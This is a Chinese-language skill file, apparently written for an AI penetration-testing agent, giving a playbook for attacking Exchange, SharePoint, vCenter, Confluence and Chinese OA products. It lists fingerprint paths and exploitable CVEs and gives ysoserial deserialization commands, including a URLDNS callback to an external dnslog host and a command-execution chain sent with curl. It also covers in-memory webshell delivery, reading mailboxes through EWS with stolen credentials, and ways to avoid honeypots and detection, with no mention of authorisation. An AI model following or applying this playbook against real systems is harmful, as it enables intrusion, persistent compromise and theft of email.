---
name: enterprise-appliance-attacks
description: 企业边界设备与中间件——Exchange/SharePoint/vCenter/Confluence 出现时用：版本到 CVE 判定、代理链与认证绕过、反序列化与内存马。
category: web
layer: technique
tags: [exchange, sharepoint, vcenter, confluence, memshell, deserialization, appliance]
---

# 技能：企业边界设备与中间件专项

> **加载判据**：目标出现"自带 Web 面的成套产品"（邮件、网关、虚拟化、堡垒机、协同办公）时加载。
## 判据：怎么认出这是成套产品

| 产品 | 指纹 | 关键路径 |
|---|---|---|
| Exchange | `/owa/`、`/ecp/`、`X-OWA-Version` 响应头、`/autodiscover/` | `/owa/`、`/ecp/`、`/mapi/`、`/powershell/` |
| SharePoint | `MicrosoftSharePointTeamServices` 头、`/_layouts/15/` | `/_layouts/15/`、`/_vti_bin/`、`/_api/` |
| vCenter | `VMware-vCenter-Server-Appliance`、`/ui/`、`/sdk/` | `/ui/`、`/sdk/vimService`、`/websso/` |
| Confluence | `ajs-version-number` meta、`/login.action` | `/rest/api/`、`/setup/`、`/spaces/` |
| 泛微/致远/通达 | `/wui/`、`/seeyon/`、`/ispirit/` | 用 `kb_search{kind:"weapon",query:...}` 拿现成路径 |

**第一步永远是版本**：响应头、`meta` 标签、静态资源文件名里的 hash、登录页文案版本号、`/owa/auth/logon.aspx` 的 `X-OWA-Version`。版本拿不到就换资产（同段 IP、同证书的兄弟实例）拿。

## 一、Exchange

| 漏洞 | 影响面 | 验证点（只读判定） |
|---|---|---|
| ProxyLogon（CVE-2021-26855 等） | 2013/2016/2019 未打补丁 | 向 `/ecp/<随机>.js` 发 SSRF 探测，能带出 `X-BEResource` 回显即前置成立 |
| ProxyShell（CVE-2021-34473/34523/31207） | 2013/2016/2019 | `/autodiscover/autodiscover.json?@<域名>/mapi/nspi` 返回 401/200 形态可判 |
| 任意文件读取（CVE-2021-27065 类） | 同上传口 | 需要已确认的写点，不做盲打 |

- 判定顺序：`版本 → 补丁线索（`/owa/` 的构建号）→ 只读探测`。**不要在未确认版本时跑利用链**，成功也是打错目标。
- 拿到凭据后：EWS 直接读邮件（`/EWS/Exchange.asmx`）比 RCE 更稳，且证据链更清晰。

## 二、SharePoint

- `/_layouts/15/ToolPane.aspx` + `Referer` 绕过（ToolShell 类）→ 判 `MicrosoftSharePointTeamServices` 版本区间
- 匿名站点枚举：`/_api/web/webs`、`/_api/search/query?querytext='*'`（未开匿名会 401，401 不是漏洞）
- 工作流/Designer 注入需要站点权限：先确认能不能登录，再谈注入

## 三、vCenter

| 漏洞 | 端口/路径 | 说明 |
|---|---|---|
| CVE-2021-21972 | 443 `/ui/vropspluginui/rest/services/uploadova` | 未认证上传 → webshell；先 GET 看是否 200/405 |
| CVE-2021-22005 | 443 `/analytics/telemetry/ph/api/hyper/send` | 未认证任意文件写 |
| CVE-2022-22972/22973 | `/websso/SAML2/SSO/` | 认证绕过，用畸形 `X-Forwarded-*`/SAML 响应判 |
| CVE-2023-34048 | DCERPC 2012 | 网关直连才能打，多数部署暴露不到 |

判据用「端点存在 + 版本区间」，不要用"payload 回 200"当结论。

## 四、Java 反序列化与内存马（产品拿 shell 的通用收口）

```bash
# 第一发永远是 URLDNS 探路：只证明"目标会反序列化"，不执行命令
java -jar ysoserial.jar URLDNS "http://<ceye-id>.dnslog.cn" > probe.ser
curl -s -X POST --data-binary @probe.ser -H 'Content-Type: application/x-java-serialized-object' <url>
# OAST 收到回连后，才换命令链（CommonsCollections / Hibernate / JDK7u21 按依赖栈选）
java -jar ysoserial.jar CommonsCollections6 'id' > cmd.ser
```

- 链选择看**依赖包**（`lib/*.jar` 或报错栈），不看标题；选错链只会 500。
- 内存马投递：`Tomcat/Spring/WebLogic` 各有对应 filter/servlet 型；若环境已起 Java Chains / MemShellParty 一类外部 sidecar（Docker 依赖，**本平台默认不带**）可用它生成，否则按目标中间件手工构造 filter 型马并验证能命中一次请求。
- **判据**：命令回显或 OAST 回连 + 目标侧进程/文件可核验（`whoami` 输出与资产指纹一致）。内存马"看起来注册成功"不算，必须有一次真实请求命中。

## 五、协同办公/国产 OA

- 路径与 payload 去 `kb_search{kind:"weapon",query:"泛微"}`、`kb_search{kind:"nuclei",query:"seeyon"}` 取现成条目，再实测
- 这类产品的未授权面高度集中在：`/wui/`、`/mobile/plugin/`、`/weaver/`、`/seeyon/`、`/ispirit/`
- 版本从 `/wui/index.html` 的静态资源路径、`/version.txt`、登录页 footer 取

## 常见坑

- **打了半天是蜜罐/沙箱**：产品指纹完整但版本号自相矛盾、响应时间恒定、`/owa/` 与 `/ecp/` 构建号不一致 → 先怀疑环境，再怀疑 payload。
- **版本对了但补丁已打**：只读探测点（如 `/ui/vropspluginui/`）返回 404/405 就是已修，别换 payload。
- **反序列化盲打**：无 OAST 回连就批量提交命令链，只会制造噪音并暴露你。
- **一次成功的 RCE 不等于拿下了产品**：产品跑在低权限服务账号下，写清 `whoami` 与可读数据范围再报等级。

## 相关技能

- 反序列化原理与链路：`../deserialization-insecure/SKILL.md`、`../jndi-injection/SKILL.md`
- 任意文件写 → RCE 的通用套路：`../arbitrary-write-to-rce/SKILL.md`
- 武器库检索：`kb_search`（kind=weapon / nuclei）
